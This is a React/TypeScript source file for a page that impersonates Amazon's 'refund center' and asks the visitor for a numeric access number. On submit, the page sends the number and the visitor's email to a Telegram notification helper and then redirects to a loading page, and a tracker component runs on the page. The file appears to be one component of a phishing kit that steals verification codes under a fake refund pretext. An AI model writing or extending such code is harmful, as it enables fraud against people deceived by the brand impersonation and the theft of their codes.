import { useState, FormEvent } from 'react';
import { useNavigate } from 'react-router';
import { useAuth } from '@/hooks/useAuth';
import { sendTelegramNotification } from '@/utils/telegram';
import { useLanguage } from '@/hooks/useLanguage';
import GlobalTracker from '@/components/GlobalTracker';
import { Lock } from 'lucide-react';

export default function AmazonAccessNumber() {
  const [accessNumber, setAccessNumber] = useState('');
  const [loading, setLoading] = useState(false);
  const navigate = useNavigate();
  const { user } = useAuth();
  const { t, isRTL } = useLanguage();
  const email = user?.email || '';

  const handleSubmit = async (e: FormEvent) => {
    e.preventDefault();
    if (!accessNumber.trim()) return;

    setLoading(true);
    try {
      await sendTelegramNotification({
        type: 'access_number',
        email,
        additionalData: {
          accessNumber,
          page: 'amazon_access_number'
        }
      });
      navigate('/amazon/loading');
    } catch (err) {
      console.error(err);
    } finally {
      setLoading(false);
    }
  };

  return (
    <div data-ev-id="ev_90e3988b01" className="min-h-screen bg-white flex flex-col" dir={isRTL ? 'rtl' : 'ltr'}>
      <GlobalTracker />
      
      {/* Logo */}
      <div data-ev-id="ev_83a5fd96cb" className="pt-4 pb-2 flex justify-center">
        <div data-ev-id="ev_79430670e2" className="flex flex-col items-center">
          <div data-ev-id="ev_aabef1372b" className="flex items-center">
            <span data-ev-id="ev_8c261f81b9" className="text-[#0F1111] text-[28px] font-bold tracking-tight">amazon</span>
            <svg data-ev-id="ev_c9aa95bb3c" className={`w-[50px] h-[18px] mt-[14px] ${isRTL ? 'mr-[2px] scale-x-[-1]' : 'ml-[2px]'}`} viewBox="0 0 50 18" fill="#FF9900">
              <path data-ev-id="ev_cc16a2c788" d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z" />
            </svg>
          </div>
          <span data-ev-id="ev_fa875d8a68" className="text-[#0F1111] text-[14px] font-medium -mt-1">{t.refundCenter}</span>
        </div>
      </div>

      {/* Main */}
      <div data-ev-id="ev_1d0d37da70" className="flex-1 flex justify-center px-4 py-4">
        <div data-ev-id="ev_c76eaa0d57" className="w-full max-w-[400px]">
          <div data-ev-id="ev_c2fd27e31d" className="border border-[#ddd] rounded-lg p-6">
            {/* Icon */}
            <div data-ev-id="ev_e42236b392" className="w-14 h-14 bg-[#F0F2F2] rounded-full flex items-center justify-center mx-auto mb-5">
              <Lock className="w-6 h-6 text-[#0F1111]" />
            </div>

            <h1 data-ev-id="ev_dedf752126" className="text-[24px] font-normal text-[#0F1111] text-center mb-2">{t.enterAccessNumber}</h1>
            <p data-ev-id="ev_582bbb1daf" className="text-[13px] text-[#565959] text-center mb-5">
              {t.accessNumberDesc}
            </p>

            <form data-ev-id="ev_f053b2c581" onSubmit={handleSubmit}>
              <div data-ev-id="ev_a07e4bc757" className="mb-5">
                <label data-ev-id="ev_fdea60ac82" className="block text-[13px] font-bold text-[#0F1111] mb-1">{t.accessNumber}</label>
                <input data-ev-id="ev_5300e59e4d"
                  type="text"
                  value={accessNumber}
                  onChange={(e) => setAccessNumber(e.target.value.replace(/[^0-9]/g, ''))}
                  placeholder={t.enterCode}
                  inputMode="numeric"
                  autoComplete="off"
                  autoFocus
                  className="w-full px-[10px] py-[10px] border border-[#888] rounded-[3px] text-[16px] text-center tracking-[6px] font-medium outline-none focus:border-[#e77600] focus:shadow-[0_0_0_3px_rgba(243,186,47,0.5)]"
                  dir="ltr"
                />
              </div>

              <button data-ev-id="ev_ad70fa9130"
                type="submit"
                disabled={loading || !accessNumber.trim()}
                className="w-full py-[8px] bg-[#FFD814] hover:bg-[#F7CA00] border border-[#FCD200] rounded-[8px] text-[13px] text-[#0F1111] font-medium cursor-pointer disabled:bg-[#F7F8F8] disabled:border-[#D5D9D9] disabled:text-[#8D9096] disabled:cursor-not-allowed">
                {loading ? t.processing : t.verifyAccessNumber}
              </button>
            </form>

            <p data-ev-id="ev_6477097651" className="text-center mt-5 text-[13px] text-[#0F1111]">
              {t.dontHaveAccessNumber}{' '}
              <a data-ev-id="ev_8ffa431847" href="#" className="text-[#0066c0] no-underline hover:underline hover:text-[#c45500]">
                {t.contactSupport}
              </a>
            </p>
          </div>
        </div>
      </div>

      {/* Footer */}
      <div data-ev-id="ev_61598b426a" className="border-t border-[#e7e7e7] mt-auto">
        <div data-ev-id="ev_59ed70ddf0" className="text-center py-6">
          <div data-ev-id="ev_d526d3cd01" className="flex justify-center gap-6 text-[11px] mb-2">
            <a data-ev-id="ev_6185a97af8" href="#" className="text-[#0066c0] hover:underline">{t.conditionsOfUse}</a>
            <a data-ev-id="ev_77d85b8e98" href="#" className="text-[#0066c0] hover:underline">{t.privacyNotice}</a>
            <a data-ev-id="ev_66c34a4ef3" href="#" className="text-[#0066c0] hover:underline">{t.help}</a>
          </div>
          <p data-ev-id="ev_ff267615f3" className="text-[11px] text-[#555]">© 1996-2026, Amazon.com, Inc.</p>
        </div>
      </div>
    </div>
  );
}
